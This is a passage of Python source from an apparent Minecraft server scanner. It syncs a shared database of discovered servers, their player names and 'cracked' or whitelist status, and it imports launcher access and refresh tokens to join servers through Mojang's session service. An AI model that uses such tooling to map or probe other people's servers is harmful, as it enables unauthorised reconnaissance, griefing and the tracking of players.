def netdb_notes_download_file(url, token, progress=None, timeout=None):
    """Download the separate notes SQLite DB directly and install it."""
    return _netdb_download_db(
        url, token, "/api/notes/db", NOTES_DB_FILE,
        _prepare_notes_downloaded_db, init_notes_db, _NOTES_DB_LOCK,
        progress=progress, timeout=timeout)


def netdb_replace_all(rows):
    """Replace the local servers table with exactly the supplied rows."""
    _ensure_server_db()
    inserted = 0
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            con.execute("BEGIN IMMEDIATE")
            con.execute("DELETE FROM server_state")
            con.execute("DELETE FROM server_history")
            con.execute("DELETE FROM server_history_unsynced")
            con.execute("DELETE FROM server_first_seen")
            try:
                con.execute("DELETE FROM history_changes")
            except Exception:
                pass
            try:
                con.execute("DELETE FROM server_rescan")
            except Exception:
                pass
            for raw in rows or []:
                if not isinstance(raw, dict):
                    continue
                ip_port = strict_ip_port(raw.get("ip_port"))
                if not ip_port:
                    continue
                try:
                    host, port = split_host_port(ip_port)
                except Exception:
                    host, port = ip_port, 25565
                try:
                    online = max(0, min(int(raw.get("players_online", 0) or 0),
                                        MAX_COUNTED_PLAYERS))
                except Exception:
                    online = 0
                try:
                    maximum = max(0, min(int(raw.get("max_players", 0) or 0),
                                        MAX_COUNTED_PLAYERS))
                except Exception:
                    maximum = 0
                try:
                    first_seen = max(0.0, float(raw.get("first_seen", 0) or 0))
                except Exception:
                    first_seen = 0.0
                try:
                    last_seen = max(0.0, float(raw.get("last_seen", 0) or 0))
                except Exception:
                    last_seen = 0.0
                try:
                    times_seen = max(1, int(raw.get("times_seen", 1) or 1))
                except Exception:
                    times_seen = 1
                now_names = _decode_player_list(raw.get("players_now"))
                ever_names = _decode_player_list(raw.get("players_ever"))
                con.execute(
                    "INSERT OR REPLACE INTO server_state (ip_port, host, port,"
                    " motd, players_online, max_players, version, protocol,"
                    " cracked, whitelist, times_seen, last_source, needs_sync,"
                    " players_now, players_ever, online)"
                    " VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 0, ?, ?, ?)",
                    (ip_port, None, port,
                     sanitize_motd(raw.get("motd", ""))[:MAX_MOTD_CHARS],
                     online, maximum,
                     sanitize_motd(raw.get("version", "") or "")[:MAX_VERSION_CHARS],
                     sanitize_protocol(raw.get("protocol")),
                     db_format.cracked_state(raw.get("cracked")),
                     sanitize_motd(raw.get("whitelist", ""))[:200],
                     times_seen,
                     str(raw.get("last_source", "") or "netdb")[:MAX_SOURCE_CHARS],
                     _encode_player_list(now_names),
                     _encode_player_list(ever_names),
                     1 if raw.get("online", 1) else 0),
                )
                db_format.insert_range(con, ip_port, first_seen, last_seen,
                                       online, maximum, now_names, (),
                                       synced=1)
                db_format.set_first_seen(
                    con, ip_port, first_seen or last_seen, replace=True)
                inserted += 1
            con.commit()
        except Exception:
            try:
                con.rollback()
            except Exception:
                pass
            raise
        finally:
            con.close()
    _notify_server_db_tab()
    return inserted


def _maintenance_due(force=False):
    if force:
        return True
    try:
        with _SERVER_DB_LOCK:
            con = _server_db_connect()
            try:
                con.execute(
                    "CREATE TABLE IF NOT EXISTS db_meta ("
                    " key TEXT PRIMARY KEY, value TEXT)")
                row = con.execute(
                    "SELECT value FROM db_meta WHERE key=? LIMIT 1",
                    (MAINTENANCE_META_KEY,)).fetchone()
                if not row:
                    return True
                return (time.time() - float(row[0])) >= MAINTENANCE_INTERVAL
            finally:
                con.close()
    except Exception:
        return True


def mark_maintenance_run():
    """Record that the full local maintenance pass completed."""
    try:
        with _SERVER_DB_LOCK:
            con = _server_db_connect()
            try:
                con.execute(
                    "CREATE TABLE IF NOT EXISTS db_meta ("
                    " key TEXT PRIMARY KEY, value TEXT)")
                con.execute(
                    "INSERT OR REPLACE INTO db_meta (key, value)"
                    " VALUES (?, ?)", (MAINTENANCE_META_KEY, str(time.time())))
                con.commit()
            finally:
                con.close()
    except Exception:
        pass


def dedupe_and_compact(force=False, verbose=False):
    """Apply the shared DB's maintenance rules locally, then reclaim space.

    The server merges same-host duplicate ports and thins old activity
    history by age.  A client that only upserts keeps deleted ports and
    local high-resolution points forever, which bloats the file, makes
    rescan tiers treat stale ports as overdue, and leaves the local DB larger
    than the server snapshot.  The pass is limited to once per
    MAINTENANCE_INTERVAL (tracked in db_meta, so separate mcscan --sync
    processes honor it too).
    """
    if NETDB_LOW_MEMORY and not force:
        return {"skipped": "low-memory"}
    if not _maintenance_due(force):
        if verbose:
            print("  local maintenance: not due", flush=True)
        return {}
    if verbose:
        print("  local maintenance: dedupe, age thinning, vacuum "
              "(this can take a minute on slow storage)...", flush=True)
    stats = deduplicate_local_db(vacuum=True, mark_dirty=True, activity=True)
    mark_maintenance_run()
    return stats


def netdb_sync_once(url, token, timeout=None, history_download=True,
                    notes_download=True, seen_names_download=True,
                    online_names_download=True, verbose=False):
    """Bidirectional sync, no row caps. Returns summary dict. Raises ConnectionError.

    Uploads loop in NETDB_MAX_UPLOAD batches until no dirty rows remain;
    downloads page through /api/sync until the server has nothing newer than
    our watermark, so arbitrarily large DBs sync completely (just in rounds).
    ``history_download``/``notes_download`` can be turned off for upload-only
    nodes such as continuous scanners, which should publish findings without
    pulling the shared activity history or other people's notes.
    ``seen_names_download=False`` and ``online_names_download=False`` leave
    ``players_ever`` / ``players_now`` out of downloaded rows; uploads still
    carry local names so the server learns them.
    """
    url = (url or "").strip().rstrip("/")
    token = (token or "").strip()
    if not url or not token:
        raise ConnectionError("enter the shared-DB URL and token first")
    if not netdb_local_db_ready():
        # A missing/empty local DB can't be repaired incrementally: the
        # last_seq cursor would only fetch later changes.  Seed it from the
        # full DB first (direct file when the server supports it).
        print("local DB missing or empty; downloading full DB first ...",
              flush=True)
        try:
            _rows, _max_seq, _now = netdb_download_file(url, token)
        except NetdbDirectDownloadUnsupported:
            _rows, _max_seq, _now = netdb_download_all(url, token)
            netdb_replace_all(_rows)
        netdb_save_config(url, token, _now, _max_seq)
    cfg = netdb_load_config()
    since = cfg.get("last_sync", 0) or 0
    last_seq = cfg.get("last_seq", 0) or 0
    _netdb_server_format(url, token, timeout=timeout)
    compress_requests = NETDB_SERVER_COMPRESSED_REQUESTS

    def post(servers, cursor, cursor_seq=None):
        wire_rows = servers
        payload = {"servers": wire_rows, "since": cursor,
                   "limit": NETDB_SERVER_PAGE,
                   "format": db_format.CURRENT_FORMAT,
                   "seen_names": bool(seen_names_download),
                   "online_names": bool(online_names_download)}
        if cursor_seq is not None:
            payload["since_seq"] = cursor_seq
        return _netdb_request(url + "/api/sync", token, method="POST",
                              payload=payload, timeout=timeout,
                              compress=compress_requests)

    # --- upload: batch until clean (flags of uncollected rows stay set) ---
    phase_started = time.time()
    uploaded = 0
    merged_on_server = 0
    last_watermark = None
    for _ in range(NETDB_MAX_ROUNDS):
        dirty_rows, watermark = netdb_collect_dirty()
        if not dirty_rows:
            break
        last_watermark = watermark
        resp = post(dirty_rows, since)
        try:
            merged_on_server += int(resp.get("merged", 0) or 0)
        except Exception:
            pass
        # Upload accepted: clear flags (only rows unchanged since collect)...
        netdb_mark_synced([r.get("ip_port") for r in dirty_rows
                           if isinstance(r, dict)], watermark)
        uploaded += len(dirty_rows)
        if len(dirty_rows) < NETDB_MAX_UPLOAD:
            break
    if verbose:
        print(f"  server upload complete: {uploaded} row(s) in "
              f"{time.time() - phase_started:.1f}s", flush=True)

    # --- download: page until drained (empty upload, advancing cursor) ---
    phase_started = time.time()
    # Preferred: seq cursor (unique per change, immune to old-timestamp
    # stragglers and boundary ties). Legacy servers without has_seq fall
    # back to the timestamp cursor with ip dedup. since_seq is always sent;
    # old servers simply ignore the unknown field.
    remote_by_ip: dict = {}
    total_remote = 0
    now = time.time()
    use_seq = False
    new_seq = last_seq
    cursor_seq = last_seq
    cursor = since
    for _ in range(NETDB_MAX_ROUNDS):
        resp = post([], cursor, cursor_seq)
        try:
            total_remote = int(resp.get("total", 0) or 0)
        except Exception:
            pass
        try:
            now = float(resp.get("now", now) or now)
        except Exception:
            pass
        if isinstance(resp, dict) and resp.get("has_seq"):
            use_seq = True
        batch = resp.get("servers", []) if isinstance(resp, dict) else []
        if not batch:
            break
        batch = [db_format.normalize_row(r)
                 for r in batch if isinstance(r, dict)]
        if not seen_names_download:
            for r in batch:
                r.pop("players_ever", None)
        if not online_names_download:
            for r in batch:
                r.pop("players_now", None)
        fresh = 0
        top_ts = cursor
        top_seq = cursor_seq
        for r in batch:
            if not isinstance(r, dict):
                continue
            if use_seq:
                try:
                    sq = int(r.get("seq", 0) or 0)
                except Exception:
                    sq = 0
                if sq > top_seq:
                    top_seq = sq
            else:
                try:
                    ts = float(r.get("last_seen", 0) or 0)
                except Exception:
                    ts = 0.0
                if ts > top_ts:
                    top_ts = ts
            ip = str(r.get("ip_port", "") or "")
            if ip and ip not in remote_by_ip:
                fresh += 1
            if ip:
                remote_by_ip[ip] = r
        if use_seq:
            # seq is unique per change: advance exactly, no overlap possible.
            if top_seq <= cursor_seq:
                break
            cursor_seq = top_seq
            if top_seq > new_seq:
                new_seq = top_seq
            if len(batch) < NETDB_PAGE_SIZE or fresh == 0:
                break
            continue
        if len(batch) < NETDB_PAGE_SIZE or fresh == 0:
            break
        # Advance past this page. Back off 1ms only when the top timestamp
        # is shared (a later page may still hold unseen rows with it);
        # unique tops advance exactly with zero re-fetch.
        try:
            ties = sum(1 for r in batch if isinstance(r, dict)
                       and float(r.get("last_seen", 0) or 0) == top_ts)
        except Exception:
            ties = 0
        nxt = top_ts - 0.001 if ties > 1 else top_ts
        if nxt <= cursor:
            break
        cursor = nxt
    remote_all = list(remote_by_ip.values())

    # ...then merge what the others found.
    inserted, updated = netdb_merge_remote(remote_all, last_watermark)
    netdb_save_config(url, token, now, new_seq if use_seq else last_seq)
    if verbose:
        print(f"  server download complete: {len(remote_all)} row(s) "
              f"(inserted {inserted}, updated {updated}) in "
              f"{time.time() - phase_started:.1f}s", flush=True)
    summary = {"uploaded": uploaded,
               "merged_on_server": merged_on_server,
               "downloaded": len(remote_all),
               "inserted": inserted, "updated": updated,
               "total_remote": total_remote,
               "now": now}
    phase_started = time.time()
    try:
        summary.update(netdb_sync_history(
            url, token, timeout=timeout, compress=compress_requests,
            download=history_download))
        if verbose:
            print(f"  history sync complete: uploaded="
                  f"{summary.get('history_uploaded', 0)} downloaded="
                  f"{summary.get('history_downloaded', 0)} in "
                  f"{time.time() - phase_started:.1f}s", flush=True)
    except Exception as exc:
        summary["history_error"] = str(exc)
        if verbose:
            print(f"  history sync failed: {exc}", flush=True)
    try:
        summary.update(netdb_notes_sync_once(
            url, token, timeout=timeout, download=notes_download))
    except Exception as exc:
        summary["notes_error"] = str(exc)
    phase_started = time.time()
    try:
        dedupe = dedupe_and_compact(verbose=verbose)
        if dedupe:
            summary["dedupe"] = dedupe
        if verbose and dedupe:
            print(f"  local maintenance complete in "
                  f"{time.time() - phase_started:.1f}s", flush=True)
    except Exception as exc:
        summary["dedupe_error"] = str(exc)
        if verbose:
            print(f"  local maintenance failed: {exc}", flush=True)
    return summary

def _canonical_note_id(value):
    try:
        return str(uuid.UUID(str(value or "").strip()))
    except Exception:
        return ""


def _sanitize_note_row(raw, now=None):
    """Validate a note row for local storage. Text None means a tombstone."""
    if not isinstance(raw, dict):
        return None
    note_id = _canonical_note_id(raw.get("id"))
    if not note_id:
        return None
    ip_port = strict_ip_port(raw.get("ip_port"))
    if not ip_port:
        return None
    text = raw.get("text", None)
    if text is not None:
        text = str(text)[:MAX_NOTE_CHARS]
        if not text.strip():
            return None
    now = now or time.time()

    def ts(value, default):
        try:
            value = float(value or 0)
        except Exception:
            return default
        if value <= 0 or value > now + 86400:
            return default
        return value

    return {
        "id": note_id,
        "ip_port": ip_port,
        "text": text,
        "created_at": ts(raw.get("created_at"), now),
        "updated_at": ts(raw.get("updated_at"), now),
    }


def notes_collect_dirty():
    _ensure_notes_db()
    import sqlite3
    with _NOTES_DB_LOCK:
        con = _notes_db_connect()
        try:
            con.row_factory = sqlite3.Row
            return [dict(r) for r in con.execute(
                "SELECT id, ip_port, text, created_at, updated_at"
                " FROM notes WHERE needs_sync=1"
                " ORDER BY updated_at ASC LIMIT ?", (MAX_NOTES_PER_SYNC,))]
        finally:
            con.close()


def notes_mark_synced(items):
    """Mark uploaded notes clean, but only if they have not changed since."""
    _ensure_notes_db()
    pairs = []
    for item in items or []:
        try:
            pairs.append((str(item["id"]), float(item["updated_at"])))
        except Exception:
            continue
    if not pairs:
        return
    with _NOTES_DB_LOCK:
        con = _notes_db_connect()
        try:
            con.executemany(
                "UPDATE notes SET needs_sync=0"
                " WHERE id=? AND updated_at=?", pairs)
            con.commit()
        finally:
            con.close()


def notes_merge_remote(notes):
    """Merge downloaded notes. Server text wins on UUID conflicts; tombstones win."""
    _ensure_notes_db()
    import sqlite3
    inserted = updated = 0
    deleted = 0
    now = time.time()
    with _NOTES_DB_LOCK:
        con = _notes_db_connect()
        try:
            con.row_factory = sqlite3.Row
            for raw in notes or []:
                note = _sanitize_note_row(raw, now)
                if not note:
                    continue
                old = con.execute(
                    "SELECT text, updated_at FROM notes WHERE id=?",
                    (note["id"],)).fetchone()
                if old is None:
                    con.execute(
                        "INSERT INTO notes (id, ip_port, text, created_at,"
                        " updated_at, needs_sync) VALUES (?, ?, ?, ?, ?, 0)",
                        (note["id"], note["ip_port"], note["text"],
                         note["created_at"], note["updated_at"]))
                    inserted += 1
                    continue
                old_text, old_updated = old[0], old[1]
                if old_text is None:
                    # Deletion is final; never resurrect.
                    continue
                if note["text"] is None:
                    con.execute(
                        "UPDATE notes SET text=NULL, updated_at=?, needs_sync=0"
                        " WHERE id=?",
                        (max(note["updated_at"], float(old_updated or 0)),
                         note["id"]))
                    updated += 1
                    deleted += 1
                elif note["text"] != old_text:
                    # The server's first-written copy is authoritative.
                    con.execute(
                        "UPDATE notes SET text=?, ip_port=?, updated_at=?,"
                        " needs_sync=0 WHERE id=?",
                        (note["text"], note["ip_port"], note["updated_at"],
                         note["id"]))
                    updated += 1
            con.commit()
            if deleted:
                try:
                    con.execute("VACUUM")
                except Exception:
                    pass
        finally:
            con.close()
    if inserted or updated:
        _notify_server_db_tab()
    return inserted, updated


def notes_replace_all(notes):
    """Replace the local notes table with exactly the supplied rows."""
    _ensure_notes_db()
    now = time.time()
    inserted = 0
    with _NOTES_DB_LOCK:
        con = _notes_db_connect()
        try:
            con.execute("BEGIN IMMEDIATE")
            con.execute("DELETE FROM notes")
            for raw in notes or []:
                note = _sanitize_note_row(raw, now)
                if not note:
                    continue
                con.execute(
                    "INSERT INTO notes (id, ip_port, text, created_at,"
                    " updated_at, needs_sync) VALUES (?, ?, ?, ?, ?, 0)",
                    (note["id"], note["ip_port"], note["text"],
                     note["created_at"], note["updated_at"]))
                inserted += 1
            con.commit()
            try:
                con.execute("VACUUM")
            except Exception:
                pass
        except Exception:
            try:
                con.rollback()
            except Exception:
                pass
            raise
        finally:
            con.close()
    _notify_server_db_tab()
    return inserted


def notes_download_all(url, token, timeout=None):
    """Download every note using the seq cursor. Raises NetdbEndpointUnsupported."""
    url = (url or "").strip().rstrip("/")
    token = (token or "").strip()
    if not url or not token:
        raise ConnectionError("enter the shared-DB URL and token first")
    cursor = 0
    by_id = {}
    max_seq = 0
    now = time.time()
    for _ in range(NETDB_MAX_ROUNDS):
        resp = _netdb_request(
            url + "/api/notes/sync", token, method="POST",
            payload={"notes": [], "since_seq": cursor, "format": 1},
            timeout=timeout)
        if not isinstance(resp, dict) or not resp.get("has_seq"):
            break
        try:
            now = float(resp.get("now", now) or now)
        except Exception:
            pass
        batch = [raw for raw in (resp.get("notes") or [])
                 if isinstance(raw, dict)]
        if not batch:
            break
        top = cursor
        for note in batch:
            try:
                seq = int(note.get("seq", 0) or 0)
            except Exception:
                seq = 0
            if seq > top:
                top = seq
            if seq > max_seq:
                max_seq = seq
            note_id = _canonical_note_id(note.get("id"))
            if note_id:
                by_id[note_id] = note
        if top <= cursor:
            break
        cursor = top
        if len(batch) < NETDB_PAGE_SIZE:
            break
    return list(by_id.values()), max_seq, now


def netdb_notes_sync_once(url, token, timeout=None, download=True):
    """Sync the separate notes DB. Returns a summary dict.

    An old server without /api/notes/* is treated as "no notes support":
    the local notes DB still works, and nothing is uploaded/downloaded.
    ``download=False`` uploads local notes (continuous scanners publish
    theirs) but never pulls notes from the server; the download cursor is
    left where a later full ``--sync`` can resume.
    """
    url = (url or "").strip().rstrip("/")
    token = (token or "").strip()
    if not url or not token:
        raise ConnectionError("enter the shared-DB URL and token first")
    summary = {"notes_uploaded": 0, "notes_merged_on_server": 0,
               "notes_downloaded": 0, "notes_inserted": 0,
               "notes_updated": 0, "notes_unsupported": False}
    notes_existed = (os.path.exists(NOTES_DB_FILE)
                     and os.path.getsize(NOTES_DB_FILE) > 0)
    downloaded_total = 0
    try:
        if not download:
            # Upload-only node: create the local notes DB if necessary,
            # but never seed it from the shared notes database.
            _ensure_notes_db()
        elif not notes_existed:
            try:
                _rows, max_seq, _now = netdb_notes_download_file(url, token)
                netdb_save_config(last_notes_seq=max_seq)
                downloaded_total = _rows
            except NetdbDirectDownloadUnsupported:
                rows, max_seq, _now = notes_download_all(url, token)
                notes_replace_all(rows)
                netdb_save_config(last_notes_seq=max_seq)
                downloaded_total = len(rows)
        else:
            _ensure_notes_db()
    except NetdbEndpointUnsupported:
        _ensure_notes_db()
        summary["notes_unsupported"] = True
        return summary

    cfg = netdb_load_config()
    last_seq = cfg.get("last_notes_seq", 0) or 0
    # In upload-only mode, send a cursor past every stored seq so upload
    # responses contain just the current state of the notes we sent, not
    # the whole shared backlog.
    upload_since = last_seq if download else (2 ** 63 - 1)
    by_id = {}

    # Upload new notes / tombstones in batches.
    for _ in range(NETDB_MAX_ROUNDS):
        batch = notes_collect_dirty()
        if not batch:
            break
        try:
            resp = _netdb_request(
                url + "/api/notes/sync", token, method="POST",
                payload={"notes": batch, "since_seq": upload_since,
                         "format": 1},
                timeout=timeout)
        except NetdbEndpointUnsupported:
            summary["notes_unsupported"] = True
            return summary
        try:
            summary["notes_merged_on_server"] += int(
                resp.get("merged", 0) or 0)
        except Exception:
            pass
        if download:
            for note in (resp.get("notes") or []):
                if not isinstance(note, dict):
                    continue
                note_id = _canonical_note_id(note.get("id"))
                if note_id:
                    by_id[note_id] = note
        notes_mark_synced(batch)
        summary["notes_uploaded"] += len(batch)
        if len(batch) < MAX_NOTES_PER_SYNC:
            break

    if not download:
        # Never advance last_notes_seq here: it is the download watermark,
        # and a later full --sync must still fetch everything we skipped.
        return summary

    # Download every note/tombstone newer than our cursor.
    cursor = last_seq
    now = time.time()
    for _ in range(NETDB_MAX_ROUNDS):
        try:
            resp = _netdb_request(
                url + "/api/notes/sync", token, method="POST",
                payload={"notes": [], "since_seq": cursor, "format": 1},
                timeout=timeout)
        except NetdbEndpointUnsupported:
            summary["notes_unsupported"] = True
            return summary
        if not isinstance(resp, dict) or not resp.get("has_seq"):
            break
        try:
            now = float(resp.get("now", now) or now)
        except Exception:
            pass
        batch = [raw for raw in (resp.get("notes") or [])
                 if isinstance(raw, dict)]
        if not batch:
            break
        top = cursor
        for note in batch:
            try:
                seq = int(note.get("seq", 0) or 0)
            except Exception:
                seq = 0
            if seq > top:
                top = seq
            note_id = _canonical_note_id(note.get("id"))
            if note_id:
                by_id[note_id] = note
        if top <= cursor:
            break
        cursor = top
        if len(batch) < NETDB_PAGE_SIZE:
            break

    inserted, updated = notes_merge_remote(list(by_id.values()))
    summary["notes_downloaded"] = max(downloaded_total, len(by_id))
    summary["notes_inserted"] = inserted
    summary["notes_updated"] = updated
    netdb_save_config(last_notes_seq=cursor)
    return summary


ICON_ENABLED = True           
ICON_SIZE = 24
ICON_MAX_DIM = 512            # reject decompression-bomb server icons
ICON_COL_EXTRA_PAD = 24       
ICON_FETCH_TIMEOUT = 2        
ICON_THREADS = 10             
ICON_PLACEHOLDER = "#ffffff"  
SKIP_CRACKED_VERSION_KEYWORDS = tuple(
    s.lower() for s in (
        "proxy",
        "e4mc",
        "maintenance",
        "maintainance",
        "§4maintenance"
    )
)


# ========================================

def _load_key_from_cwd():
    if os.path.exists(SHODAN_KEY_PATH):
        with open(SHODAN_KEY_PATH, "r", encoding="utf-8") as f:
            k = f.readline().strip()
            return k or None
    return None

def _save_key_to_cwd(k: str):
    with open(SHODAN_KEY_PATH, "w", encoding="utf-8") as f:
        f.write(k.strip() + "\n")

def ensure_shodan_key_ui(parent) -> str | None:
    """
    Main-thread only. If no key file exists, prompt the user and save it.
    Returns the key or None if the user cancels.
    (Qt port: password-masked QInputDialog via qt_helpers.)
    """
    return _qt_ensure_shodan_key_ui(parent)

# ========================================

def _load_mc_accounts():
    if not os.path.exists(MC_ACCOUNTS_FILE):
        return {"accounts": [], "active_uuid": ""}
    try:
        with open(MC_ACCOUNTS_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        if not isinstance(data, dict):
            return {"accounts": [], "active_uuid": ""}
        data.setdefault("accounts", [])
        data.setdefault("active_uuid", "")
        return data
    except Exception:
        return {"accounts": [], "active_uuid": ""}

def _save_mc_accounts(data):
    """Persist accounts. Returns True on success — callers must report False
    loudly (a root-owned/unwritable mc_accounts.json otherwise fails silent
    and every later action mysteriously 'does nothing')."""
    try:
        with open(MC_ACCOUNTS_FILE, "w", encoding="utf-8") as f:
            json.dump(data, f, indent=2)
        return True
    except Exception:
        return False


def _mc_save_error(action="save accounts"):
    return (f"Could not {action}: {MC_ACCOUNTS_FILE} is not writable.\n"
            f"Usual cause: the file is owned by root (from an old sudo run).\n"
            f"Fix: sudo chown $USER {MC_ACCOUNTS_FILE}")

def _account_key(account):
    return (account.get("uuid") or account.get("name") or "").strip()

def _normalize_mc_account(name, profile_id, access_token, refresh_token=""):
    profile_id = (profile_id or "").replace("-", "").strip()
    return {
        "name": (name or "").strip(),
        "uuid": profile_id,
        "access_token": (access_token or "").strip(),
        "refresh_token": (refresh_token or "").strip(),
        "msa_client_id": "",
        "token_source": "manual",
        "source": "manual",
        "imported_at": time.time()
    }

def upsert_mc_accounts(accounts):
    """Merge accounts into storage. Returns (data, saved_ok).

    No active account: whitelist checks rotate across all stored accounts.
    (Old files may still carry an active_uuid key; it is ignored.)
    """
    data = _load_mc_accounts()
    existing = {}
    for account in data.get("accounts", []):
        key = _account_key(account)
        if key:
            existing[key] = account
    for account in accounts:
        account = dict(account)
        account.pop("active_uuid", None)
        key = _account_key(account)
        if not key:
            continue
        merged = dict(existing.get(key, {}))
        merged.update(account)
        existing[key] = merged
    data["accounts"] = list(existing.values())
    data.pop("active_uuid", None)
    saved = _save_mc_accounts(data)
    return data, saved

def import_prism_accounts(path=PRISM_ACCOUNTS_PATH):
    """Import accounts from Prism Launcher's accounts.json.

    Returns (imported, skipped). Accounts with a cached access token import
    directly; accounts with only an MSA refresh token (Prism only refreshes
    the last-used account, so the rest usually have no access token) import
    as refresh-only placeholders — probe them (Test Selected / Probe All)
    to fetch fresh access tokens. Re-imports never wipe already-stored
    tokens: empty values are stripped before merging.
    """
    with open(path, "r", encoding="utf-8") as f:
        data = json.load(f)
    imported = []
    skipped = []
    entries = data.get("accounts", []) if isinstance(data, dict) else []
    for idx, raw in enumerate(entries):
        if not isinstance(raw, dict):
            skipped.append((f"entry #{idx}", "not an account object"))
            continue
        profile = raw.get("profile") or {}
        ygg = raw.get("ygg") or {}
        xrp_mc = raw.get("xrp-mc") or {}
        msa = raw.get("msa") or {}
        name = (profile.get("name") or ygg.get("username")
                or raw.get("name") or "")
        profile_id = (profile.get("id") or ygg.get("uuid")
                      or raw.get("profileId") or "")
        label = name or profile_id or f"entry #{idx}"
        token_source = ""
        access_token = ""
        if ygg.get("token"):
            access_token = ygg.get("token")
            token_source = "Prism ygg"
        elif xrp_mc.get("token"):
            access_token = xrp_mc.get("token")
            token_source = "Prism xrp-mc (fallback)"
        elif raw.get("accessToken"):
            access_token = raw.get("accessToken")
            token_source = "Prism accessToken"
        refresh_token = (msa.get("refresh_token") or raw.get("refreshToken") or "")
        if not (name or "").strip() or not (profile_id or "").strip():
            skipped.append((label, "no name/UUID in Prism profile — launch the account in Prism once"))
            continue
        if not access_token and not refresh_token:
            skipped.append((label, "no usable token (no access token and no MSA refresh token)"))
            continue
        account = _normalize_mc_account(name, profile_id, access_token, refresh_token)
        account["source"] = "Prism Launcher"
        account["token_source"] = token_source or ("Prism MSA refresh" if refresh_token else "")
        account["has_xrp_mc_token"] = bool(xrp_mc.get("token"))
        account["has_ygg_token"] = bool(ygg.get("token"))
        account["msa_client_id"] = (msa.get("client_id") or raw.get("msa-client-id")
                                    or raw.get("msaClientId") or "")
        # Strip empties so merging can't blank a good stored token.
        account = {k: v for k, v in account.items() if v not in ("", None)}
        if not account.get("name") or not account.get("uuid"):
            skipped.append((label, "name/UUID did not survive cleanup"))
            continue
        imported.append(account)
    saved = True
    if imported:
        _, saved = upsert_mc_accounts(imported)
    return imported, skipped, saved

def minecraft_sha1_hexdigest(*parts):
    digest = hashlib.sha1()
    for part in parts:
        digest.update(part)
    value = int.from_bytes(digest.digest(), "big", signed=True)
    return format(value, "x")

def verify_minecraft_join(account, server_hash):
    query = urllib.parse.urlencode({
        "username": account.get("name", ""),
        "serverId": server_hash
    })
    req = urllib.request.Request(
        "https://sessionserver.mojang.com/session/minecraft/hasJoined?" + query,
        headers={"User-Agent": "MC-Scanner"}
    )
    for attempt in range(3):
        try:
            with urllib.request.urlopen(req, timeout=6) as resp:
                raw = resp.read().decode("utf-8")
                if resp.status == 200 and raw:
                    data = json.loads(raw)
                    expected_id = (account.get("uuid") or "").replace("-", "").lower()
                    returned_id = (data.get("id") or "").replace("-", "").lower()
                    returned_name = (data.get("name") or "").lower()
                    if returned_id == expected_id or returned_name == (account.get("name") or "").lower():
                        return True
        except urllib.error.HTTPError as exc:
            if exc.code != 204:
                raise
        except Exception:
            return False
    return False

def minecraft_join_server(account, server_hash, verify=False):
    payload = json.dumps({
        "accessToken": account.get("access_token", ""),
        "selectedProfile": account.get("uuid", ""),
        "serverId": server_hash
    }).encode("utf-8")
    req = urllib.request.Request(
        "https://sessionserver.mojang.com/session/minecraft/join",
        data=payload,
        headers={"Content-Type": "application/json", "User-Agent": "MC-Scanner"},
        method="POST"
    )
    with urllib.request.urlopen(req, timeout=6) as resp:
        if not (200 <= resp.status < 300):
            raise MinecraftSessionError(f"Join failed: HTTP {resp.status}")
    if verify and not verify_minecraft_join(account, server_hash):
        raise MinecraftSessionError("Mojang hasJoined did not verify after join")
    return True

def _http_json(url, payload, headers=None, timeout=12):
    data = json.dumps(payload).encode("utf-8")
    req = urllib.request.Request(
        url,
        data=data,
        headers={"Content-Type": "application/json", "User-Agent": "MC-Scanner", **(headers or {})},
        method="POST"
    )
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        raw = resp.read().decode("utf-8")
        return json.loads(raw) if raw else {}

def refresh_minecraft_account(account):
    refresh_token = account.get("refresh_token") or ""
    client_id = account.get("msa_client_id") or "00000000402b5328"
    if not refresh_token:
        return None
    form = urllib.parse.urlencode({
        "client_id": client_id,
        "refresh_token": refresh_token,
        "grant_type": "refresh_token",
        "redirect_uri": "https://login.live.com/oauth20_desktop.srf",
        "scope": "XboxLive.signin offline_access"
    }).encode("utf-8")
    token_req = urllib.request.Request(
        "https://login.live.com/oauth20_token.srf",
        data=form,
        headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "MC-Scanner"},
        method="POST"
    )
    with urllib.request.urlopen(token_req, timeout=12) as resp:
        msa = json.loads(resp.read().decode("utf-8"))
    msa_access = msa.get("access_token")
    if not msa_access:
        return None
    xbl = _http_json("https://user.auth.xboxlive.com/user/authenticate", {
        "Properties": {
            "AuthMethod": "RPS",
            "SiteName": "user.auth.xboxlive.com",
            "RpsTicket": "d=" + msa_access
        },
        "RelyingParty": "http://auth.xboxlive.com",
        "TokenType": "JWT"
    })
    xbl_token = xbl.get("Token")
    uhs = ((xbl.get("DisplayClaims") or {}).get("xui") or [{}])[0].get("uhs")
    xsts = _http_json("https://xsts.auth.xboxlive.com/xsts/authorize", {
        "Properties": {
            "SandboxId": "RETAIL",
            "UserTokens": [xbl_token]
        },
        "RelyingParty": "rp://api.minecraftservices.com/",
        "TokenType": "JWT"
    })
    xsts_token = xsts.get("Token")
    uhs = (((xsts.get("DisplayClaims") or {}).get("xui") or [{}])[0].get("uhs")) or uhs
    mc = _http_json("https://api.minecraftservices.com/authentication/login_with_xbox", {
        "identityToken": f"XBL3.0 x={uhs};{xsts_token}"
    })
    mc_token = mc.get("access_token")
    if not mc_token:
        return None
    profile_req = urllib.request.Request(
        "https://api.minecraftservices.com/minecraft/profile",
        headers={"Authorization": "Bearer " + mc_token, "User-Agent": "MC-Scanner"}
    )
    with urllib.request.urlopen(profile_req, timeout=12) as resp:
        profile = json.loads(resp.read().decode("utf-8"))
    refreshed = dict(account)
    refreshed["access_token"] = mc_token
    refreshed["refresh_token"] = msa.get("refresh_token") or refresh_token
    refreshed["uuid"] = (profile.get("id") or refreshed.get("uuid") or "").replace("-", "")
    refreshed["name"] = profile.get("name") or refreshed.get("name") or ""
    refreshed["msa_client_id"] = client_id
    refreshed["token_source"] = "Minecraft Services refresh"
    upsert_mc_accounts([refreshed])
    return refreshed

def _mojang_http_error_detail(exc):
    """Body excerpt for logs; Mojang 403s usually carry no useful text."""
    try:
        body = exc.read().decode("utf-8", errors="replace")[:1000]
    except Exception:
        body = ""
    return " ".join(body.split())[:180]


def ensure_minecraft_session_join(account, server_hash, cooldown=None, retries=None):
    if cooldown is None:
        cooldown = MOJANG_RATE_LIMIT_COOLDOWN
    if retries is None:
        retries = MOJANG_JOIN_RETRIES
    rate_attempts = 0
    refreshed_once = False
    while True:
        try:
